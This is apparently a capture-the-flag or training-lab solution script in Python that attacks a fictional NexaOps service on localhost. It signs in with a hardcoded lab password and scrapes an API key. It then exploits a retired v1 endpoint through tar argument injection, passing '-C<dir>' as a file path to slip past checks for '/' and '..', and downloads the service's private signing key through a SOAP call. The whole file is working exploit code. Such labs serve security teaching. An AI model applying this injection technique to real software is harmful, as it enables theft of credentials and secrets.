#!/usr/bin/env python3
"""Lab 46 solution: a configuration bundle from the retired v1 (argument injection, then the SOAP download).

Signs in as marcus.chen and copies the API key from My account, then:
  1. REST v2: builds the "agent" preset bundle;
  2. SOAP ConfigBundles FetchBundle: downloads it and reads where the signing key lives;
  3. REST v1 (retired, still answered): builds a bundle whose "paths" are tar options (-C<dir>) plus the key file;
  4. SOAP FetchBundle again: unpacks the bundle and prints the signing key.
Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import base64
import http.cookiejar
import io
import json
import os
import re
import sys
import tarfile
import urllib.error
import urllib.parse
import urllib.request
from xml.sax.saxutils import escape

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
NS = "urn:nexaops:agent:configbundles:v1"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def api(self, method, path, body=None):
        request = urllib.request.Request(f"{self.url}{path}", method=method,
                                         data=None if body is None else json.dumps(body).encode(),
                                         headers={"Authorization": f"Bearer {self.key}",
                                                  "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                return response.status, json.loads(response.read() or b"{}")
        except urllib.error.HTTPError as exc:
            return exc.code, json.loads(exc.read() or b"{}")

    def fetch_bundle(self, bundle_id):
        """SOAP 1.1 ConfigBundles.FetchBundle: the bundle's files, unpacked."""
        envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="{NS}" '
                    f'xmlns:wsse="{WSSE}"><s:Header><wsse:Security><wsse:UsernameToken>'
                    f"<wsse:Username>{USER}</wsse:Username><wsse:Password>{escape(self.key)}</wsse:Password>"
                    f"</wsse:UsernameToken></wsse:Security></s:Header><s:Body><t:FetchBundle>"
                    f"<bundleId>{escape(bundle_id)}</bundleId></t:FetchBundle></s:Body></s:Envelope>")
        request = urllib.request.Request(f"{self.url}/soap/ConfigBundles", data=envelope.encode(),
                                         headers={"Content-Type": "text/xml; charset=utf-8",
                                                  "SOAPAction": f'"{NS}/FetchBundle"'})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                text = response.read().decode()
        except urllib.error.HTTPError as exc:
            fail(f"FetchBundle({bundle_id}) failed: {exc.read().decode()[:300]}")
        content = re.search(r"<content>([A-Za-z0-9+/=]*)</content>", text)
        if not content:
            fail(f"FetchBundle({bundle_id}) returned no content")
        with tarfile.open(fileobj=io.BytesIO(base64.b64decode(content.group(1))), mode="r:gz") as tar:
            return {m.name: tar.extractfile(m).read().decode() for m in tar.getmembers() if m.isfile()}


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    # 1. v2: a preset bundle of the agent's own configuration.
    status, bundle = nx.api("POST", "/api/v2/config/bundles", {"preset": "agent"})
    if status != 201:
        fail(f"could not build the agent preset: {status} {bundle}")
    print(f"[+] v2 bundle {bundle['id']} ({', '.join(bundle['files'])}), collected from {bundle['config_root']}")

    # 2. SOAP: download it; the agent configuration says where the signing key is kept.
    agent_yaml = nx.fetch_bundle(bundle["id"]).get("nexaops-agent/agent.yaml", "")
    match = re.search(r"signing_key_file:\s*(\S+)", agent_yaml)
    if not match:
        fail("the agent configuration does not name the signing key file")
    key_dir, key_name = match.group(1).rsplit("/", 1)
    print(f"[+] signing key file: {match.group(1)} (outside {bundle['config_root']})")

    # 3. The retired v1 endpoint (documented in /api/v1/openapi.json) takes free paths; tar reads "-C<dir>" as an
    #    option. Neither element starts with "/" nor contains "..".
    spec = nx.api("GET", "/api/v1/openapi.json")[1]
    if "/v1/config/bundles" not in spec.get("paths", {}):
        fail("the v1 reference does not list /v1/config/bundles")
    paths = [f"-C{key_dir}", key_name]
    status, stolen = nx.api("POST", "/api/v1/config/bundles", {"paths": paths})
    if status != 201:
        fail(f"v1 refused the paths {paths}: {status} {stolen.get('error', {}).get('message')}")
    print(f"[+] v1 bundle {stolen['id']} with paths {paths}: {', '.join(stolen['files'])}")

    # 4. SOAP: download the second bundle — it holds the signing key.
    files = nx.fetch_bundle(stolen["id"])
    key = files.get(key_name, "").strip()
    if not key:
        fail("the bundle does not contain the key file")
    print(f"[+] bundle signing key of bundle-api-01: {key}")


if __name__ == "__main__":
    main()
